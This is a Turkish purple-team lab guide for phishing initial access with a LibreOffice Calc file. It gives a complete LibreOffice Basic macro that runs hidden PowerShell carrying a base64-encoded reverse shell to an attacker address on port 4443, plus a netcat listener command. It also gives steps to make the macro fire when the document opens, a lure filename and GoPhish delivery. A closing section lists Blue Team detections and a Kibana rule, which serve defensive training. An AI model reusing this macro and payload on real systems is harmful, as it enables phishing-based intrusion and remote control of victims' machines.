# LibreOffice Calc makro ile Initial Access (T1566.001)

> Kurbanda MS Office yok → phishing eki olarak **LibreOffice Calc (.ods)** kullanıyoruz. Aynı MITRE:
> **T1566.001** (Spearphishing Attachment) + **T1204.002** (User Execution) + **T1059.001** (PowerShell).
> Tek fark: makro **VBA değil LibreOffice Basic**, ve PowerShell'i doğuran süreç **`EXCEL.EXE` değil
> `soffice.bin`** → Blue Team kuralını buna göre uyarladık (`docs/04-blue-team-kibana.md`).
>
> **Sadece izole lab kurban VM'inde.** Saldırgan Kali = `192.168.4.155`, ilk shell portu `4443`
> (Kali'de dinle: `nc -lvnp 4443`).

## 1) LibreOffice Basic makrosu
Bu makro, gizli bir PowerShell reverse shell'i **base64 `-EncodedCommand`** ile çalıştırır
(obfuscation, T1027 — ayrıca Blue Team bunu `-enc` imzasından yakalar → güzel Purple hikayesi).

```basic
Sub OnOpen
    Dim sExe As String, sArgs As String
    sExe  = Environ("SystemRoot") & "\System32\WindowsPowerShell\v1.0\powershell.exe"
    ' -EncodedCommand = UTF-16LE base64. Payload: 192.168.4.155:4443 reverse shell.
    sArgs = "-WindowStyle Hidden -ExecutionPolicy Bypass -NoProfile -EncodedCommand " & _
        "JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAFMAeQBzAHQAZQBtAC4ATgBlAHQALgBTAG8AYwBrAGUAdABzAC4A" & _
        "VABDAFAAQwBsAGkAZQBuAHQAKAAnADEAOQAyAC4AMQA2ADgALgA0AC4AMQA1ADUAJwAsADQANAA0ADMAKQA7ACQA" & _
        "cwA9ACQAYwAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAPQAwAC4ALgA2ADUA" & _
        "NQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAPQAkAHMALgBSAGUAYQBkACgAJABiACwAMAAsACQA" & _
        "YgAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsAJABkAD0AKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAA" & _
        "VABlAHgAdAAuAEEAUwBDAEkASQBFAG4AYwBvAGQAaQBuAGcAKQAuAEcAZQB0AFMAdAByAGkAbgBnACgAJABiACwA" & _
        "MAAsACQAaQApADsAJAByAD0AKABpAGUAeAAgACQAZAAgADIAPgAmADEAfABPAHUAdAAtAFMAdAByAGkAbgBnACkA" & _
        "OwAkAHMAYgA9ACgAWwB0AGUAeAB0AC4AZQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQApAC4ARwBlAHQA" & _
        "QgB5AHQAZQBzACgAJAByACsAJwBQAFMAPgAgACcAKQA7ACQAcwAuAFcAcgBpAHQAZQAoACQAcwBiACwAMAAsACQA" & _
        "cwBiAC4ATABlAG4AZwB0AGgAKQA7ACQAcwAuAEYAbAB1AHMAaAAoACkAfQA="
    Shell(sExe, 0, sArgs, False)   ' Windowstyle 0 = gizli, async
End Sub
```
> Base64 nasıl üretildi (referans): PowerShell tek-satır reverse shell'i (bkz.
> `artifacts/red/powershell/reverse-shell.ps1`, port 4443) UTF-16LE base64:
> `echo -n '<ps-one-liner>' | iconv -t UTF-16LE | base64 -w0`

## 2) Zararlı .ods'yi oluşturma (kurban VM'de LibreOffice ile)
1. **LibreOffice Calc** aç → biraz tuzak içerik yaz (ör. "Güvenlik Kontrol Listesi").
2. **Tools > Macros > Edit Macros** (Basic IDE açılır).
3. Sol ağaçta **DOKÜMAN adının** altında `Standard > Module1` seç (⚠️ "My Macros" değil — makro
   dosyayla birlikte gitsin). Yukarıdaki `Sub OnOpen`'ı yapıştır.
4. **Tools > Customize > Events** sekmesi. **Save In:** dokümanı seç. **"Open Document"** olayına
   `Macro...` ile bu dokümanın `Standard.Module1.OnOpen`'ını ata. OK.
5. **Save As → .ods** (veya .xls). Dosya adı ikna edici olsun: `Guvenlik_Kontrol_Listesi.ods`.
6. GoPhish'te e-posta ekine bunu koy (`docs/02-red-team.md` §5.3).

## 3) Kurban tarafında ne olur (T1204.002)
Kurban .ods'yi açınca LibreOffice **"Enable Macros / Makroları Etkinleştir"** sorar (macro security).
Kullanıcı etkinleştirince → `OnOpen` → gizli `powershell.exe` (soffice.bin child) → Kali'ye reverse
shell (4443). Initial Access + Execution tamam.

**Kali'de önce dinleyici:** `nc -lvnp 4443`  → sonra 5.6'da Meterpreter'a yükselt.

## 4) Blue Team karşılığı (bunu göstereceğiz)
- Process ağacı: **`soffice.bin` → `powershell.exe`** (çok anormal = makro imzası).
- `powershell.exe` komut satırında **`-EncodedCommand`** (base64) = güçlü IOC.
- Kibana ana kuralı: `process.parent.name: soffice.bin and process.name: powershell.exe`
  (bkz. `docs/04-blue-team-kibana.md`).
